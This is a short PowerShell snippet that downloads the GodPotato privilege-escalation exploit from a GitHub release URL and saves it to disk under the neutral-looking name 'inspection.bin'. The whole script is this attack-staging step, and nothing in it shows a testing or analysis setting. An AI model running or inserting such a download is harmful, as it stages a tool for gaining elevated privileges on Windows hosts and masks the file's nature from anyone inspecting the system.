$wc = New-Object Net.WebClient
$b = $wc.DownloadData("https://github.com/BeichenDream/GodPotato/releases/download/V1.20/GodPotato-NET4.exe")
[IO.File]::WriteAllBytes("inspection.bin", $b)
